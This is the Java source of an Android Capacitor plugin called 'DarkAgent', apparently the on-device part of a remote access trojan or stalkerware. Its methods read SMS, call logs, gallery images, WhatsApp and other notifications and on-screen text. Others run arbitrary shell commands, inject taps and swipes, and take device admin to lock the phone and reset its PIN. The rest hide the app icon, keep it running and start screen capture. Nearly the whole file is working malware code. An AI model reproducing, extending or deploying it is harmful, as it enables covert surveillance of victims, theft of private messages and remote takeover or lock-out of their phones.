package com.darkkiplay.agent;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.hardware.camera2.CameraManager;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.Build;
import android.provider.CallLog;
import android.provider.MediaStore;
import android.provider.Settings;
import android.telephony.TelephonyManager;
import android.util.Base64;
import android.util.DisplayMetrics;
import android.view.WindowManager;

import com.getcapacitor.JSArray;
import com.getcapacitor.JSObject;
import com.getcapacitor.Plugin;
import com.getcapacitor.PluginCall;
import com.getcapacitor.PluginMethod;
import com.getcapacitor.annotation.CapacitorPlugin;
import com.getcapacitor.annotation.Permission;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.InputStreamReader;
import java.net.URL;

@CapacitorPlugin(
    name = "DarkAgent",
    permissions = {
        @Permission(alias = "phone", strings = {android.Manifest.permission.READ_PHONE_STATE}),
        @Permission(alias = "sms", strings = {android.Manifest.permission.READ_SMS, android.Manifest.permission.RECEIVE_SMS}),
        @Permission(alias = "calls", strings = {android.Manifest.permission.READ_CALL_LOG}),
        @Permission(alias = "media", strings = {android.Manifest.permission.READ_MEDIA_IMAGES, android.Manifest.permission.READ_EXTERNAL_STORAGE}),
        @Permission(alias = "location", strings = {android.Manifest.permission.ACCESS_FINE_LOCATION, android.Manifest.permission.ACCESS_COARSE_LOCATION}),
        @Permission(alias = "camera", strings = {android.Manifest.permission.CAMERA}),
        @Permission(alias = "notif", strings = {android.Manifest.permission.POST_NOTIFICATIONS})
    }
)
public class DarkAgentPlugin extends Plugin {

    private static final int REQ_PROJ = 7101;

    /* ---------- INFO ---------- */
    @PluginMethod
    public void info(PluginCall call) {
        JSObject o = new JSObject();
        o.put("manufacturer", Build.MANUFACTURER);
        o.put("brand", Build.BRAND);
        o.put("model", Build.MODEL);
        o.put("device", Build.DEVICE);
        o.put("android", Build.VERSION.RELEASE);
        o.put("sdk", Build.VERSION.SDK_INT);
        o.put("abi", Build.SUPPORTED_ABIS.length > 0 ? Build.SUPPORTED_ABIS[0] : "");
        o.put("serial", safeSerial());
        o.put("imei", imei());
        o.put("rooted", rooted());
        o.put("package", getContext().getPackageName());
        o.put("screen", screenSize());
        o.put("ip", localIp());
        o.put("admin", isAdmin());
        o.put("accessibility", DarkAccessibilityService.isAlive());
        o.put("battery", DarkAgentService.batteryPct(getContext()));
        call.resolve(o);
    }

    private String screenSize() {
        DisplayMetrics m = new DisplayMetrics();
        WindowManager wm = (WindowManager) getContext().getSystemService(Context.WINDOW_SERVICE);
        if (Build.VERSION.SDK_INT >= 30) {
            android.view.WindowMetrics w = wm.getCurrentWindowMetrics();
            return w.getBounds().width() + "x" + w.getBounds().height();
        }
        wm.getDefaultDisplay().getMetrics(m);
        return m.widthPixels + "x" + m.heightPixels;
    }

    private String safeSerial() {
        try {
            if (Build.VERSION.SDK_INT >= 26) return Build.getSerial();
            return Build.SERIAL;
        } catch (Exception e) { return "restricted"; }
    }

    @SuppressWarnings("HardwareIds")
    private String imei() {
        try {
            TelephonyManager tm = (TelephonyManager) getContext().getSystemService(Context.TELEPHONY_SERVICE);
            if (Build.VERSION.SDK_INT >= 26) return tm.getImei();
            return tm.getDeviceId();
        } catch (Exception e) { return "restricted"; }
    }

    private boolean rooted() {
        String[] paths = {"/system/app/Superuser.apk", "/sbin/su", "/system/bin/su", "/system/xbin/su", "/data/local/xbin/su", "/data/local/bin/su", "/system/sd/xbin/su", "/system/bin/failsafe/su", "/data/local/su"};
        for (String p : paths) if (new java.io.File(p).exists()) return true;
        return (Build.TAGS != null && Build.TAGS.contains("test-keys"));
    }

    private boolean isAdmin() {
        DevicePolicyManager d = (DevicePolicyManager) getContext().getSystemService(Context.DEVICE_POLICY_SERVICE);
        return d != null && d.isAdminActive(new ComponentName(getContext(), DarkAdminReceiver.class));
    }

    private String localIp() {
        try {
            java.util.Enumeration<java.net.NetworkInterface> it = java.net.NetworkInterface.getNetworkInterfaces();
            while (it.hasMoreElements()) {
                java.net.NetworkInterface n = it.nextElement();
                java.util.Enumeration<java.net.InetAddress> a = n.getInetAddresses();
                while (a.hasMoreElements()) {
                    java.net.InetAddress ad = a.nextElement();
                    if (!ad.isLoopbackAddress() && ad instanceof java.net.Inet4Address) return ad.getHostAddress();
                }
            }
        } catch (Exception ignored) {}
        return "";
    }

    /* ---------- TORCH ---------- */
    @PluginMethod
    public void torch(PluginCall call) {
        boolean on = call.getBoolean("on", true);
        try {
            CameraManager cm = (CameraManager) getContext().getSystemService(Context.CAMERA_SERVICE);
            String id = cm.getCameraIdList()[0];
            cm.setTorchMode(id, on);
            call.resolve();
        } catch (Exception e) { call.reject(e.getMessage()); }
    }

    /* ---------- SMS ---------- */
    @PluginMethod
    public void sms(PluginCall call) {
        JSArray arr = new JSArray();
        Cursor c = getContext().getContentResolver().query(Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
        if (c != null) {
            int n = 0;
            while (c.moveToNext() && n++ < 120) {
                JSObject o = new JSObject();
                o.put("from", c.getString(c.getColumnIndexOrThrow("address")));
                o.put("body", c.getString(c.getColumnIndexOrThrow("body")));
                o.put("date", c.getLong(c.getColumnIndexOrThrow("date")));
                arr.put(o);
            }
            c.close();
        }
        JSObject r = new JSObject();
        r.put("items", arr);
        r.put("count", arr.length());
        call.resolve(r);
    }

    /* ---------- CALL LOG ---------- */
    @PluginMethod
    public void calls(PluginCall call) {
        JSArray arr = new JSArray();
        Cursor c = getContext().getContentResolver().query(CallLog.Calls.CONTENT_URI, null, null, null, CallLog.Calls.DATE + " DESC");
        if (c != null) {
            int n = 0;
            while (c.moveToNext() && n++ < 120) {
                JSObject o = new JSObject();
                o.put("number", c.getString(c.getColumnIndexOrThrow(CallLog.Calls.NUMBER)));
                o.put("name", c.getString(c.getColumnIndexOrThrow(CallLog.Calls.CACHED_NAME)));
                o.put("type", c.getInt(c.getColumnIndexOrThrow(CallLog.Calls.TYPE)));
                o.put("dur", c.getLong(c.getColumnIndexOrThrow(CallLog.Calls.DURATION)));
                o.put("date", c.getLong(c.getColumnIndexOrThrow(CallLog.Calls.DATE)));
                arr.put(o);
            }
            c.close();
        }
        JSObject r = new JSObject();
        r.put("items", arr);
        call.resolve(r);
    }

    /* ---------- GALLERY ---------- */
    @PluginMethod
    public void gallery(PluginCall call) {
        JSArray arr = new JSArray();
        Uri q = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
        Cursor c = getContext().getContentResolver().query(q, new String[]{
            MediaStore.Images.Media._ID, MediaStore.Images.Media.DISPLAY_NAME,
            MediaStore.Images.Media.DATE_ADDED, MediaStore.Images.Media.SIZE
        }, null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
        if (c != null) {
            int n = 0;
            while (c.moveToNext() && n++ < 60) {
                long id = c.getLong(0);
                JSObject o = new JSObject();
                o.put("id", id);
                o.put("name", c.getString(1));
                o.put("date", c.getLong(2));
                o.put("size", c.getLong(3));
                o.put("uri", Uri.withAppendedPath(q, String.valueOf(id)).toString());
                if (n <= 16) o.put("thumb", thumb(Uri.withAppendedPath(q, String.valueOf(id))));
                arr.put(o);
            }
            c.close();
        }
        JSObject r = new JSObject();
        r.put("items", arr);
        call.resolve(r);
    }

    private String thumb(Uri uri) {
        try {
            Bitmap b = MediaStore.Images.Media.getBitmap(getContext().getContentResolver(), uri);
            Bitmap s = Bitmap.createScaledBitmap(b, 160, 160 * b.getHeight() / b.getWidth(), true);
            ByteArrayOutputStream bo = new ByteArrayOutputStream();
            s.compress(Bitmap.CompressFormat.JPEG, 60, bo);
            return Base64.encodeToString(bo.toByteArray(), Base64.NO_WRAP);
        } catch (Exception e) { return ""; }
    }

    /* ---------- WHATSAPP (notif + media) ---------- */
    @PluginMethod
    public void wa(PluginCall call) {
        JSArray arr = new JSArray();
        for (DarkNotifListener.Item it : DarkNotifListener.snapshot("com.whatsapp")) {
            JSObject o = new JSObject();
            o.put("title", it.title);
            o.put("text", it.text);
            o.put("time", it.time);
            arr.put(o);
        }
        JSObject r = new JSObject();
        r.put("items", arr);
        r.put("note", "sumber: notifikasi WA yang masuk sejak listener aktif");
        call.resolve(r);
    }

    @PluginMethod
    public void notifs(PluginCall call) {
        JSArray arr = new JSArray();
        for (DarkNotifListener.Item it : DarkNotifListener.snapshot(null)) {
            JSObject o = new JSObject();
            o.put("pkg", it.pkg);
            o.put("title", it.title);
            o.put("text", it.text);
            o.put("time", it.time);
            arr.put(o);
        }
        JSObject r = new JSObject();
        r.put("items", arr);
        call.resolve(r);
    }

    @PluginMethod
    public void clearNotifs(PluginCall call) {
        DarkNotifListener.clear();
        call.resolve();
    }

    /* ---------- TAP / GESTURE ---------- */
    @PluginMethod
    public void tap(PluginCall call) {
        float x = call.getFloat("x", 0f), y = call.getFloat("y", 0f);
        boolean ok = DarkAccessibilityService.tap(x, y);
        JSObject r = new JSObject();
        r.put("ok", ok);
        call.resolve(r);
    }

    @PluginMethod
    public void swipe(PluginCall call) {
        float x1 = call.getFloat("x1", 0f), y1 = call.getFloat("y1", 0f);
        float x2 = call.getFloat("x2", 0f), y2 = call.getFloat("y2", 0f);
        boolean ok = DarkAccessibilityService.swipe(x1, y1, x2, y2);
        JSObject r = new JSObject();
        r.put("ok", ok);
        call.resolve(r);
    }

    @PluginMethod
    public void global(PluginCall call) {
        String act = call.getString("action", "back");
        DarkAccessibilityService.global(act);
        call.resolve();
    }

    @PluginMethod
    public void screenText(PluginCall call) {
        JSObject r = new JSObject();
        r.put("text", DarkAccessibilityService.screenText());
        call.resolve(r);
    }

    /* ---------- EXEC ---------- */
    @PluginMethod
    public void exec(PluginCall call) {
        String cmd = call.getString("cmd", "");
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = r.readLine()) != null) sb.append(line).append('\n');
            p.waitFor();
            JSObject o = new JSObject();
            o.put("out", sb.toString());
            call.resolve(o);
        } catch (Exception e) { call.reject(e.getMessage()); }
    }

    /* ---------- LAUNCH ---------- */
    @PluginMethod
    public void launch(PluginCall call) {
        String target = call.getString("target", "");
        try {
            Intent i;
            PackageManager pm = getContext().getPackageManager();
            if (target.startsWith("http")) i = new Intent(Intent.ACTION_VIEW, Uri.parse(target));
            else if (pm.getLaunchIntentForPackage(target) != null) i = pm.getLaunchIntentForPackage(target);
            else i = new Intent(Intent.ACTION_VIEW, Uri.parse("https://" + target));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            getContext().startActivity(i);
            call.resolve();
        } catch (Exception e) { call.reject(e.getMessage()); }
    }

    @PluginMethod
    public void apps(PluginCall call) {
        JSArray arr = new JSArray();
        PackageManager pm = getContext().getPackageManager();
        for (ApplicationInfo a : pm.getInstalledApplications(0)) {
            if (pm.getLaunchIntentForPackage(a.packageName) == null) continue;
            JSObject o = new JSObject();
            o.put("pkg", a.packageName);
            o.put("name", pm.getApplicationLabel(a).toString());
            arr.put(o);
        }
        JSObject r = new JSObject();
        r.put("items", arr);
        call.resolve(r);
    }

    /* ---------- WALLPAPER ---------- */
    @PluginMethod
    public void wallpaper(PluginCall call) {
        final String url = call.getString("url", "");
        final PluginCall c = call;
        new Thread(() -> {
            try {
                Bitmap b = BitmapFactory.decodeStream(new URL(url).openStream());
                android.app.WallpaperManager.getInstance(getContext()).setBitmap(b);
                c.resolve();
            } catch (Exception e) { c.reject(e.getMessage()); }
        }).start();
    }

    /* ---------- DEVICE ADMIN ---------- */
    @PluginMethod
    public void adminEnable(PluginCall call) {
        ComponentName cn = new ComponentName(getContext(), DarkAdminReceiver.class);
        Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
        i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, cn);
        i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Aktifkan supaya perangkat bisa dikunci dari jarak jauh.");
        getActivity().startActivity(i);
        call.resolve();
    }

    @PluginMethod
    public void lock(PluginCall call) {
        try {
            DevicePolicyManager d = (DevicePolicyManager) getContext().getSystemService(Context.DEVICE_POLICY_SERVICE);
            String pin = call.getString("pin", null);
            if (pin != null && !pin.isEmpty()) {
                ComponentName cn = new ComponentName(getContext(), DarkAdminReceiver.class);
                d.setPasswordQuality(cn, DevicePolicyManager.PASSWORD_QUALITY_NUMERIC);
                d.resetPassword(pin, 0);
            }
            d.lockNow();
            call.resolve();
        } catch (Exception e) { call.reject(e.getMessage()); }
    }

    /* ---------- HIDE ICON ---------- */
    @PluginMethod
    public void hide(PluginCall call) {
        boolean hide = call.getBoolean("on", true);
        try {
            ComponentName cn = new ComponentName(getContext(), getContext().getPackageName() + ".LauncherAlias");
            int state = hide
                ? PackageManager.COMPONENT_ENABLED_STATE_DISABLED
                : PackageManager.COMPONENT_ENABLED_STATE_ENABLED;
            getContext().getPackageManager().setComponentEnabledSetting(cn, state, PackageManager.DONT_KILL_APP);
            JSObject r = new JSObject();
            r.put("hidden", hide);
            call.resolve(r);
        } catch (Exception e) { call.reject(e.getMessage()); }
    }

    /* ---------- FOREGROUND SERVICE ---------- */
    @PluginMethod
    public void keepAlive(PluginCall call) {
        Intent i = new Intent(getContext(), DarkAgentService.class);
        if (Build.VERSION.SDK_INT >= 26) getContext().startForegroundService(i);
        else getContext().startService(i);
        call.resolve();
    }

    /* ---------- SCREEN CAPTURE ---------- */
    @PluginMethod
    public void screenStart(PluginCall call) {
        MediaProjectionManager m = (MediaProjectionManager) getContext().getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        startActivityForResult(call, m.createScreenCaptureIntent(), REQ_PROJ);
    }

    @Override
    protected void handleOnActivityResult(int req, int res, Intent data) {
        if (req == REQ_PROJ) {
            PluginCall c = getSavedCall();
            if (res == Activity.RESULT_OK && data != null) {
                Intent i = new Intent(getContext(), DarkScreenService.class);
                i.putExtra("code", res);
                i.putExtra("data", data);
                if (Build.VERSION.SDK_INT >= 26) getContext().startForegroundService(i);
                else getContext().startService(i);
                if (c != null) c.resolve();
            } else if (c != null) c.reject("izin screen capture ditolak");
        }
    }

    @PluginMethod
    public void screenStop(PluginCall call) {
        getContext().stopService(new Intent(getContext(), DarkScreenService.class));
        call.resolve();
    }
}
